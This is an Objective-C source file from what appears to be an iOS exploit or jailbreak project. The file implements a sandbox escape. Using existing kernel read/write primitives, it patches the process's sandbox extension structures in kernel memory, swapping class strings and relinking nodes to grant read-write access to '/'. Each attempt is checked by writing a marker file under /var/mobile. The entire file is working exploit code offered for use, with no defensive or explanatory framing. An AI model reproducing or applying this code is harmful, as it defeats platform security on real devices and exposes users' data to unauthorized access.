//
//  sbx.m
//  lara
//
//  Created by ruter on 05.04.26.
//

#import <Foundation/Foundation.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <dlfcn.h>
#include <string.h>
#include <stdarg.h>
#include <limits.h>
#include <stdlib.h>
#include <dirent.h>
#include <sys/stat.h>
#include <sys/sysctl.h>
#include <sys/xattr.h>
#include <mach/machine.h>

#include "sbx.h"
#include "lara_utils.h"
#include "krw_bridge.h"
#include "offsets.h"
#include "offsets_profile.h"
#include "libkrw.h"

#define MAC_SYS_SANDBOX_EXTENSION_ISSUE 461

extern int64_t sandbox_extension_consume(const char *extension_token);

typedef void (*sbx_log_callback_t)(const char *message);
static sbx_log_callback_t g_sbx_log = NULL;

void sbx_setlogcallback(sbx_log_callback_t callback) {
    g_sbx_log = callback;
}

static void sbx_log(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void sbx_log(const char *fmt, ...) {
    char buf[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (g_sbx_log) g_sbx_log(buf);
    printf("(sbx) %s\n", buf); fflush(stdout);
    NSLog(@"%s", buf);
}

#define KRW_LEN 0x20

// 来自签名 Profile 的结构偏移（不再硬编码，随 profile 校验结果动态生效）。
#define OFF_PROC_PROC_RO       off_proc_p_proc_ro
#define OFF_PROC_COMM          off_proc_p_name
#define OFF_PROC_RO_UCRED      off_proc_ro_p_ucred
#define OFF_UCRED_CR_LABEL     off_ucred_cr_label
#define OFF_LABEL_SANDBOX      off_label_l_perpolicy_sandbox
// sandbox extension 节点布局在当前支持的 iOS 27.x 上保持稳定（不在 lara profile 字段中）。
#define OFF_SANDBOX_EXT_SET    0x10
#define OFF_EXT_DATA           0x40
#define OFF_EXT_DATALEN        0x48

extern uint64_t VM_MIN_KERNEL_ADDRESS;
extern uint64_t t1sz_boot;
extern uint64_t pac_mask;

static inline uint64_t xpaci(uint64_t a) {
    // 使用签名 profile 的 VA 规则剥离 PAC/保留 MTE tag，不依赖 arm64e 专属 XPACI 指令，
    // 因而可作为 arm64 插件宿主的动态框架加载。
    return lara_profile_preserve_ptr(a);
}

static inline uint64_t signptr(uint64_t v) {
    return lara_profile_preserve_ptr(v);
}

#define S(x) ({ uint64_t _v = xpaci(x); signptr(_v); })
static inline uint64_t sbx_pac39(uint64_t raw) {
    return lara_profile_preserve_ptr(raw);
}
#define K(x) (lara_profile_is_kptr((uint64_t)(x)) && lara_profile_normalize_ptr((uint64_t)(x)) > VM_MIN_KERNEL_ADDRESS)

static int g_sbx_escaped = 0;

static int sbx_escape_once(uint64_t self_proc) {
    if (!self_proc) self_proc = ourproc();
    if (!self_proc) { sbx_log("ourproc failed"); return -1; }
    uint64_t proc_ro = sbx_pac39(ds_kread64(self_proc + OFF_PROC_PROC_RO));
    if (!K(proc_ro)) { sbx_log("proc_ro invalid"); return -1; }
    uint64_t ucred = sbx_pac39(ds_kread64(proc_ro + OFF_PROC_RO_UCRED));
    if (!K(ucred)) { sbx_log("ucred invalid"); return -1; }
    uint64_t label = sbx_pac39(ds_kread64(ucred + OFF_UCRED_CR_LABEL));
    uint64_t sandbox = K(label) ? sbx_pac39(ds_kread64(label + OFF_LABEL_SANDBOX)) : 0;
    uint64_t ext_set = K(sandbox) ? sbx_pac39(ds_kread64(sandbox + OFF_SANDBOX_EXT_SET)) : 0;
    sbx_log("proc_ro=0x%llx ucred=0x%llx label=0x%llx sandbox=0x%llx ext_set=0x%llx",
            proc_ro, ucred, label, sandbox, ext_set);
    if (!K(ext_set)) { sbx_log("ext_set invalid"); return -1; }

    // Preferred path when the process already owns a read-write extension
    // (bucket 0, e.g. its app-container extension): patch only that existing
    // extension's path/length in place. No list pointers or class-string
    // pointers are written, so hardware MTE tag stores stay consistent (#101).
    uint64_t hdr0 = sbx_pac39(ds_kread64(ext_set + 0*8));
    if (K(hdr0)) {
        uint64_t ext0 = sbx_pac39(ds_kread64(hdr0 + 0x08));
        for (int gi = 0; gi < 64 && K(ext0); gi++) {
            uint64_t d0 = 0, l0 = 0;
            if (ds_kread64_checked(ext0 + OFF_EXT_DATA, &d0) && K(d0) &&
                ds_kread64_checked(ext0 + OFF_EXT_DATALEN, &l0) && l0 >= 1) {
                uint64_t orig0 = 0;
                (void)ds_kread64_checked(d0, &orig0);
                sbx_log("bucket0 existing hdr=0x%llx ext=0x%llx data=0x%llx len=0x%llx",
                        hdr0, ext0, d0, l0);
                uint8_t pbuf[8] = { '/', 0, 0, 0, 0, 0, 0, 0 };
                ds_kwrite(d0, pbuf, 8);
                ds_kwrite64(ext0 + OFF_EXT_DATALEN, 1);
                int fd0 = open("/var/mobile/.rooootwashere", O_WRONLY | O_CREAT | O_TRUNC, 0644);
                sbx_log("test open /var/mobile/.rooootwashere fd=%d errno=%d (bucket0 existing)", fd0, errno);
                if (fd0 >= 0) {
                    // Verify xattr access too — container-class extensions
                    // grant file I/O but not xattr ops (#148).
                    errno = 0;
                    int xr = setxattr("/var/mobile/.rooootwashere",
                                      "com.apple.lara.sbxtest", "1", 1, 0, 0);
                    int xe = errno;
                    if (xr == 0) {
                        removexattr("/var/mobile/.rooootwashere",
                                    "com.apple.lara.sbxtest", 0);
                    }
                    close(fd0);
                    unlink("/var/mobile/.rooootwashere");
                    if (xr == 0) {
                        sbx_log("escaped! (file+xattr verified)");
                        return 0;
                    }
                    sbx_log("bucket0 file ok but xattr failed errno=%d; trying next method", xe);
                }
                ds_kwrite64(d0, orig0);
                ds_kwrite64(ext0 + OFF_EXT_DATALEN, l0);
            }
            uint64_t nextExtRaw = 0;
            if (!ds_kread64_checked(ext0 + 0x00, &nextExtRaw)) break;
            uint64_t nextExt = sbx_pac39(nextExtRaw);
            if (!K(nextExt) || nextExt == ext0) break;
            ext0 = nextExt;
        }
    } else {
        sbx_log("no bucket0 class node");
    }

    // Option A seed: ask libsandbox to issue + consume a real read-write
    // extension for a probe directory in our container. The kernel then
    // creates the bucket-0 class node and class string pointer with correct
    // tags; we only patch that extension's path/length in place (no pointer
    // synthesis, so hardware MTE stays consistent, #101).
    {
        typedef char *(*sbx_issue_fn)(const char *, const char *, uint32_t);
        sbx_issue_fn issue = (sbx_issue_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_issue_file_to_self");
        if (!issue) issue = (sbx_issue_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_issue_file");
        if (!issue) {
            sbx_log("seed: sandbox_extension_issue_file_to_self unavailable");
        } else {
            NSArray<NSString *> *caches = NSSearchPathForDirectoriesInDomains(NSCachesDirectory, NSUserDomainMask, YES);
            NSString *probeDir = caches.count ? [caches.firstObject stringByAppendingPathComponent:@"ThreeAppBypass/sbx_probe"] : nil;
            if (probeDir.length) {
                [[NSFileManager defaultManager] createDirectoryAtPath:probeDir withIntermediateDirectories:YES attributes:nil error:nil];
                const char *probePath = probeDir.fileSystemRepresentation;
                errno = 0;
                char *tok = issue("com.apple.app-sandbox.read-write", probePath, 0);
                if (!tok) {
                    sbx_log("seed: issue failed errno=%d (%s)", errno, strerror(errno));
                } else {
                    int64_t handle = sandbox_extension_consume(tok);
                    free(tok);
                    if (handle < 0) {
                        sbx_log("seed: consume failed handle=%lld errno=%d", (long long)handle, errno);
                    } else {
                        uint64_t newSet = sbx_pac39(ds_kread64(sandbox + OFF_SANDBOX_EXT_SET));
                        uint64_t h0 = K(newSet) ? sbx_pac39(ds_kread64(newSet + 0*8)) : 0;
                        uint64_t e0 = K(h0) ? sbx_pac39(ds_kread64(h0 + 0x08)) : 0;
                        sbx_log("seed: issued handle=%lld newSet=0x%llx hdr0=0x%llx ext0=0x%llx",
                                (long long)handle, newSet, h0, e0);
                        for (int gi = 0; gi < 64 && K(e0); gi++) {
                            uint64_t eh = 0, d0 = 0, l0 = 0;
                            if (ds_kread64_checked(e0 + 0x08, &eh) && eh == (uint64_t)handle &&
                                ds_kread64_checked(e0 + OFF_EXT_DATA, &d0) && K(d0) &&
                                ds_kread64_checked(e0 + OFF_EXT_DATALEN, &l0) && l0 >= 1) {
                                uint64_t orig0 = 0;
                                (void)ds_kread64_checked(d0, &orig0);
                                uint8_t pbuf[8] = { '/', 0, 0, 0, 0, 0, 0, 0 };
                                ds_kwrite(d0, pbuf, 8);
                                ds_kwrite64(e0 + OFF_EXT_DATALEN, 1);
                                int fd0 = open("/var/mobile/.rooootwashere", O_WRONLY | O_CREAT | O_TRUNC, 0644);
                                sbx_log("test open /var/mobile/.rooootwashere fd=%d errno=%d (seed extension)", fd0, errno);
                                if (fd0 >= 0) {
                                    errno = 0;
                                    int xr = setxattr("/var/mobile/.rooootwashere",
                                                      "com.apple.lara.sbxtest", "1", 1, 0, 0);
                                    if (xr == 0) removexattr("/var/mobile/.rooootwashere",
                                                              "com.apple.lara.sbxtest", 0);
                                    close(fd0);
                                    unlink("/var/mobile/.rooootwashere");
                                    if (xr == 0) {
                                        sbx_log("escaped! (seed, file+xattr verified)");
                                        return 0;
                                    }
                                    sbx_log("seed file ok but xattr failed errno=%d", errno);
                                }
                                ds_kwrite64(d0, orig0);
                                ds_kwrite64(e0 + OFF_EXT_DATALEN, l0);
                                break;
                            }
                            uint64_t nextRaw = 0;
                            if (!ds_kread64_checked(e0 + 0x00, &nextRaw)) break;
                            uint64_t next = sbx_pac39(nextRaw);
                            if (!K(next) || next == e0) break;
                            e0 = next;
                        }
                    }
                }
            }
        }
    }

    // Option B: pick one existing class node in bucket 4 (read class), move only that node to bucket 0.
    uint64_t prev = 0, hdr = sbx_pac39(ds_kread64(ext_set + 4*8));
    int guard = 0;
    while (K(hdr) && guard++ < 64) {
        uint64_t ext = sbx_pac39(ds_kread64(hdr + 0x08));
        if (K(ext)) {
            uint64_t data = ds_kread64(ext + OFF_EXT_DATA);
            uint64_t dl = ds_kread64(ext + OFF_EXT_DATALEN);
            if (K(data) && dl >= 0x41) break;
        }
        prev = hdr;
        hdr = sbx_pac39(ds_kread64(hdr + 0x00));
    }
    if (!K(hdr)) { sbx_log("no suitable class node in bucket 4"); return -1; }
    uint64_t ext_raw = 0, data = 0, dl = 0;
    if (!ds_kread64_checked(hdr + 0x08, &ext_raw)) { sbx_log("ext read failed"); return -1; }
    uint64_t ext = sbx_pac39(ext_raw);
    if (!K(ext)) { sbx_log("ext invalid 0x%llx", ext); return -1; }
    if (!ds_kread64_checked(ext + OFF_EXT_DATA, &data) || !K(data)) {
        sbx_log("chosen ext data invalid 0x%llx; aborting before hdr write", data);
        return -1;
    }
    if (!ds_kread64_checked(ext + OFF_EXT_DATALEN, &dl) || dl < 0x41) {
        sbx_log("chosen ext len invalid 0x%llx (need >=0x41); aborting", dl);
        return -1;
    }
    uint64_t classPtr = data + 0x20;
    if (!K(classPtr)) { sbx_log("class ptr invalid 0x%llx", classPtr); return -1; }
    sbx_log("chosen hdr=0x%llx ext=0x%llx data=0x%llx len=0x%llx classPtr=0x%llx",
            hdr, ext, data, dl, classPtr);

    // Pre-write validation of oldClassPtr before touching classPtr data.
    uint64_t preOldClass = 0;
    if (!ds_kread64_checked(hdr + 0x10, &preOldClass) || !K(preOldClass)) {
        sbx_log("pre-write oldClassPtr invalid (0x%llx); aborting before any write", preOldClass);
        return -1;
    }
    uint64_t classWord0 = 0;
    uint64_t cptr_aligned = sbx_pac39(preOldClass) & ~0xfULL;
    if (kread64(cptr_aligned, &classWord0) == 0) {
        char preview[9];
        memcpy(preview, &classWord0, 8);
        for (int i = 0; i < 8; i++) if (preview[i] < 0x20 || preview[i] > 0x7e) preview[i] = '.';
        preview[8] = 0;
        sbx_log("pre-write oldClassPtr=0x%llx first_qword=0x%llx ascii='%s'",
                preOldClass, classWord0, preview);
    }

    const char *rw = "com.apple.app-sandbox.read-write";
    uint8_t cls[33]; memset(cls, 0, sizeof(cls)); memcpy(cls, rw, strlen(rw));
    uint64_t oldClassPtr = 0;
    if (!ds_kread64_checked(hdr + 0x10, &oldClassPtr) || !K(oldClassPtr)) {
        sbx_log("old hdr class ptr invalid 0x%llx; aborting before hdr write", oldClassPtr);
        return -1;
    }

    // Preferred path: overwrite the existing class-string allocation in place.
    // hdr+0x10 keeps its kernel-created pointer and MTE tag (no synthesized
    // tagged pointer that can mismatch hardware MTE tags on A19 Pro, #101).
    // The old string is 26 chars + NUL; the new string is 32 chars + NUL. If
    // the byte at +32 is already NUL (32-byte kalloc slot padding/next zero),
    // write exactly the 32 chars and rely on that existing terminator.
    uint64_t oldStr[4] = {0, 0, 0, 0};
    int oldStrOk = 1;
    for (int q = 0; q < 4; q++) {
        if (!ds_kread64_checked(oldClassPtr + (uint64_t)q * 8, &oldStr[q])) { oldStrOk = 0; break; }
    }
    uint64_t oldTail32 = 0;
    if (!ds_kread64_checked(oldClassPtr + 32, &oldTail32)) oldTail32 = 0xffffffffffffffffULL;
    bool moved = false;
    bool inPlaceTried = false;
    if (oldStrOk && (oldTail32 & 0xffULL) == 0) {
        inPlaceTried = true;
        int wrote = 1;
        for (int q = 0; q < 4; q++) {
            uint64_t v = 0; memcpy(&v, cls + q * 8, 8);
            if (!ds_kwrite64_checked(oldClassPtr + (uint64_t)q * 8, v)) { wrote = 0; break; }
        }
        for (int q = 0; q < 4 && wrote; q++) {
            uint64_t got = 0, want = 0;
            memcpy(&want, cls + q * 8, 8);
            if (!ds_kread64_checked(oldClassPtr + (uint64_t)q * 8, &got) || got != want) wrote = 0;
        }
        if (wrote) {
            sbx_log("class string written in-place at 0x%llx (existing NUL at +32)", oldClassPtr);
            // Move the class node from bucket 4 (read) to bucket 0 (read-write).
            uint64_t next = sbx_pac39(ds_kread64(hdr + 0x00));
            if (prev) ds_kwrite64(prev + 0x00, next);
            else ds_kwrite64(ext_set + 4*8, next);
            uint64_t newhead = sbx_pac39(ds_kread64(ext_set + 0*8));
            ds_kwrite64(hdr + 0x00, newhead);
            ds_kwrite64(ext_set + 0*8, hdr);
            moved = true;
            uint8_t pbuf[8] = { '/', 0, 0, 0, 0, 0, 0, 0 };
            ds_kwrite(data, pbuf, 8);
            ds_kwrite64(ext + OFF_EXT_DATALEN, 1);
            int fd_w = open("/var/mobile/.rooootwashere", O_WRONLY | O_CREAT | O_TRUNC, 0644);
            sbx_log("test open /var/mobile/.rooootwashere fd=%d errno=%d (in-place class string)", fd_w, errno);
            if (fd_w >= 0) {
                close(fd_w);
                unlink("/var/mobile/.rooootwashere");
                sbx_log("escaped!");
                return 0;
            }
            // Restore the original class string before trying the fallback.
            for (int q = 0; q < 4; q++) ds_kwrite64_checked(oldClassPtr + (uint64_t)q * 8, oldStr[q]);
        } else {
            for (int q = 0; q < 4; q++) ds_kwrite64_checked(oldClassPtr + (uint64_t)q * 8, oldStr[q]);
        }
    }
    if (!inPlaceTried) {
        sbx_log("in-place class string unavailable (oldTail32=0x%llx); using class buffer", oldTail32);
    }

    // Fallback: write the new class string into the existing extension data
    // allocation and repoint hdr+0x10. Needed when the old string's +32 byte
    // is not NUL (no room for the longer class name without a pointer swap).
    for (int q = 0; q < 4; q++) {
        uint64_t v = 0; memcpy(&v, cls + q * 8, 8);
        if (!ds_kwrite64_checked(classPtr + (uint64_t)q * 8, v)) {
            sbx_log("class string write failed q=%d", q);
            return -1;
        }
    }
    uint64_t tail = 0;
    if (!ds_kread64_checked(classPtr + 32, &tail)) { sbx_log("class tail read failed"); return -1; }
    tail = (tail & ~0xffULL) | 0ULL;
    if (!ds_kwrite64_checked(classPtr + 32, tail)) { sbx_log("class tail write failed"); return -1; }
    for (int q = 0; q < 4; q++) {
        uint64_t got = 0, want = 0; memcpy(&want, cls + q * 8, 8);
        if (!ds_kread64_checked(classPtr + (uint64_t)q * 8, &got) || got != want) {
            sbx_log("class string verify failed q=%d", q);
            return -1;
        }
    }
    if (!moved) {
        uint64_t next = sbx_pac39(ds_kread64(hdr + 0x00));
        if (prev) ds_kwrite64(prev + 0x00, next);
        else ds_kwrite64(ext_set + 4*8, next);
        uint64_t newhead = sbx_pac39(ds_kread64(ext_set + 0*8));
        ds_kwrite64(hdr + 0x00, newhead);
        ds_kwrite64(ext_set + 0*8, hdr);
    }
    uint8_t pbuf[8] = { '/', 0, 0, 0, 0, 0, 0, 0 };
    ds_kwrite(data, pbuf, 8);
    ds_kwrite64(ext + OFF_EXT_DATALEN, 1);
    if (!ds_kwrite64_checked(hdr + 0x10, classPtr)) {
        sbx_log("hdr class ptr write failed; restoring 0x%llx", oldClassPtr);
        ds_kwrite64_checked(hdr + 0x10, oldClassPtr);
        return -1;
    }
    uint64_t verifyClassPtr = 0;
    if (!ds_kread64_checked(hdr + 0x10, &verifyClassPtr) || verifyClassPtr != classPtr) {
        sbx_log("hdr class ptr verify failed got=0x%llx want=0x%llx; restoring",
                verifyClassPtr, classPtr);
        ds_kwrite64_checked(hdr + 0x10, oldClassPtr);
        return -1;
    }
    int fd_w = open("/var/mobile/.rooootwashere", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    sbx_log("test open /var/mobile/.rooootwashere fd=%d errno=%d (class-ptr fallback)", fd_w, errno);
    if (fd_w >= 0) {
        close(fd_w);
        unlink("/var/mobile/.rooootwashere");
        sbx_log("escaped!");
        return 0;
    }
    sbx_log("sandbox escape verification failed (errno=%d: %s)", errno, strerror(errno));
    return -1;
}

int sbx_escape(uint64_t self_proc) {
    if (g_sbx_escaped) {
        sbx_log("sandbox already escaped in this process; skipping re-escape");
        return 0;
    }
    int rc = sbx_escape_once(self_proc);
    if (rc == 0) g_sbx_escaped = 1;
    return rc;
}

